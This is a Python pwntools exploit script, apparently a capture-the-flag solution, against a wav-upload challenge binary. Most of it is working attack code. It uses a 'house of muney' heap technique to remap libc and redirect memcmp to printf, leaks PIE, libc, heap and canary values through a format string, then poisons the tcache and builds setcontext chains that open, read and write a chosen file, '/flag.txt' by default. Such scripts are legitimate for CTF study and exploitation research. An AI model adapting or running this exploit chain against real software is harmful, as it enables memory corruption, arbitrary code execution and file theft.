#!/usr/bin/env python3

import sys
from pwn import *

exe = context.binary = ELF("/shared/challenge", checksec=False)

LIBDIR = "/shared/lib"
LOADER = f"{LIBDIR}/ld-linux-x86-64.so.2"
BIN = [LOADER, "--library-path", LIBDIR, exe.path]
libc = ELF("/shared/lib/libc.so.6", checksec=False)
context.log_level = "info"
context.terminal = ["tmux", "splitw", "-h"]

gdbscript = """
set pagination off
directory /home/ctf/glibc

tbreak main
continue

info sharedlibrary libc
show debug-file-directory

# break *do_upload+0x1ac
# info breakpoints
continue
"""

io = None

"""
helpers 
"""

def start():
    if args.GDB:
        return gdb.debug(BIN, gdbscript=gdbscript)
    return process(BIN)

def upload(filename, size, data, note):
    assert size == len(data)
    io.recvuntil(b"> ")
    io.sendline(b"1")

    io.recvuntil(b"file name: ")
    io.sendline(filename)

    io.recvuntil(b"Enter size of wav file: ")
    io.sendline(str(size).encode())

    io.recvuntil(b"Enter wav file data: ")
    io.send(data)

    io.recvuntil(b"notes: ")
    io.sendline(note)

    io.recvuntil(b"uploaded into slot")
    io.recvline()


def unload(idx):
    io.recvuntil(b"> ")
    io.sendline(b"3")

    io.recvuntil(b"slot index: ")
    io.sendline(str(idx).encode())
    io.recvline()

def convert(idx):
    io.recvuntil(b"> ")
    io.sendline(b"2")

    io.recvuntil(b"slot index: ")
    io.sendline(str(idx).encode())

"""
stage 1
"""

def achunk(yes=0):
    w = b"adata"
    ov = p16(0x0040)
    p = bytes(p64(0)*4 + p64(0x21) + p64(0)*3 + p64(0x51) + p64(0)*4 + b"\x40")
    if yes:
        upload(b"xyz", len(w), w, p)
    else:
        upload(b"xyz", len(w), w, b"note")

def vchunk():
    size = 0x1ff000 # 
    total = 0x200_000 + 0x28000
    w = b""
    w += b"w00tw00t"*4

    w += p64(0x30)         # prev_size 
    w += p64((total - 0x30) | 2) # size | 2 (IS_MMAPED)
    w = w.ljust(size,b"A")

    upload(b"zyx", len(w), w, b"bb")

def modlibc():
    REMAP = 0x230_000
    LO    = 0x231_000 - 0x28_000 - 0x10
    COPY_LEN = REMAP - LO

    c = bytearray(REMAP)
    c[LO:LO + COPY_LEN] = libc.read(0, COPY_LEN)

    dsym = libc.get_section_by_name(".dynsym")
    memcmp_idx = next(i for i, s in enumerate(dsym.iter_symbols()) if s.name == "memcmp")
    de = LO + dsym.header.sh_addr + memcmp_idx * 24
    c[de + 4] = 0x12
    c[de + 8:de + 16] = p64(libc.sym["printf"])

    upload(b"xxx", len(c), bytes(c), b"abc")

def fmtchunk(n=70):
    parts = []
    for i in range(1, n + 1):
        parts.append(b"%" + str(i).encode() + b"$p")

    fmt = b"|" + b".".join(parts) + b"|\x00"
    upload(b"xxc", len(fmt), fmt, b"cba")

def parse_leak(n=70):
    io.recvuntil(b"|")
    leak = io.recvuntil(b"|", timeout=4).rstrip(b"|")

    v = [int(x, 16) if x.startswith(b"0x") else 0 for x in leak.split(b".")]
    if len(v) < n:
        raise ValueError(f"short leak: {len(v)} values, expected {n}")

    bases = {
        "pie_base": v[0] - 0x4020,
        "libc_base": v[30] - 0x2a1ca,
        "heap": v[20] - 0x360,
        "canary": v[16],
    }

    print("leak:", v)
    print("pie_base =", hex(bases["pie_base"]))
    print("libc_base =", hex(bases["libc_base"]))
    print("heap =", hex(bases["heap"]))
    print("canary =", hex(bases["canary"]))
    return bases

def modmemcmp():
    modlibc()

def stage1():
    # unload libc.so.6 segment
    achunk()
    vchunk()
    unload(0)
    achunk(1)
    unload(1)

    # Modify libc .dynsym: memcmp -> printf
    modlibc()

    # leaking memory
    fmtchunk()
    convert(2)
    bases = parse_leak()
    return bases


"""
stage 2 
"""

def orwchunk(addr, lb, path=b"/flag.txt"):
    sc = lb + libc.sym["setcontext"]
    oa = lb + libc.sym["openat"]
    rd = lb + libc.sym["read"]
    wr = lb + libc.sym["write"]
    ex = lb + libc.sym["exit"]
    pr = lb + 0x10c08d

    U0, U1, U2 = 0x000, 0x200, 0x400
    PTH, TMP, FP = 0x5d0, 0x600, 0x780
    S0, S1, S2 = 0xa00, 0xc00, 0xe00

    w = bytearray(b"\x00" * 0x1000)

    def uctx(o, x, y, z, ip, sp):
        w[o + 0x68:o + 0x70] = p64(x)
        w[o + 0x70:o + 0x78] = p64(y)
        w[o + 0x88:o + 0x90] = p64(z)
        w[o + 0xa0:o + 0xa8] = p64(sp)
        w[o + 0xa8:o + 0xb0] = p64(ip)
        w[o + 0xe0:o + 0xe8] = p64(addr + FP)
        w[o + 0x1c0:o + 0x1c4] = p32(0x1f80)

    uctx(U0, 0xffffffffffffff9c, addr + PTH, 0, oa, addr + S0)
    uctx(U1, 3, addr + TMP, 0x100, rd, addr + S1)
    uctx(U2, 1, addr + TMP, 0x100, wr, addr + S2)

    w[S0:S0 + 24] = p64(pr) + p64(addr + U1) + p64(sc)
    w[S1:S1 + 24] = p64(pr) + p64(addr + U2) + p64(sc)
    w[S2:S2 + 24] = p64(pr) + p64(0) + p64(ex)
    w[PTH:PTH + len(path) + 1] = path + b"\x00"
    return bytes(w)

def stage2(bases, path=b"/flag.txt"):
    pie = bases["pie_base"]
    lb = bases["libc_base"]
    hp = bases["heap"]

    got = pie + 0x6020
    ad = hp + 0x2f0
    sc = lb + libc.sym["setcontext"]

    g8 = p64(0) + p64(sc)
    m = (ad >> 12) ^ got

    p = bytearray(b"A" * 0x20)
    p[0x20:0x28] = p64(0x21)
    p += p64(m)
    p += p64(0)

    bad = set((0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20))
    if any(x in bad for x in p):
        log.warning("delimiter in tcache poison payload, retrying")
        return False

    unload(2)
    upload(b"xxa", 0x18, b"\x11" * 0x18, b"a")
    unload(2)
    unload(0)

    upload(b"xxb", 0x38, b"C" * 0x38, bytes(p))
    unload(0)

    upload(b"xxa", 0x18, b"\x11" * 0x18, b"a")
    upload(b"xxd", 0x10, g8, b"a")

    unload(0)
    w = orwchunk(hp + 0x5c0, lb, path=path)
    upload(b"xxe", len(w), w, b"a")
    convert(0)
    return True


"""
main
"""    
def main(path=b"/flag.txt"):
    global io

    io = start()
    bases = stage1()    # house of muney
    stage2(bases, path) # code execution

    io.interactive()


if __name__ == "__main__":
    path = sys.argv[1].encode() if len(sys.argv) > 1 else b"/flag.txt"
    main(path)
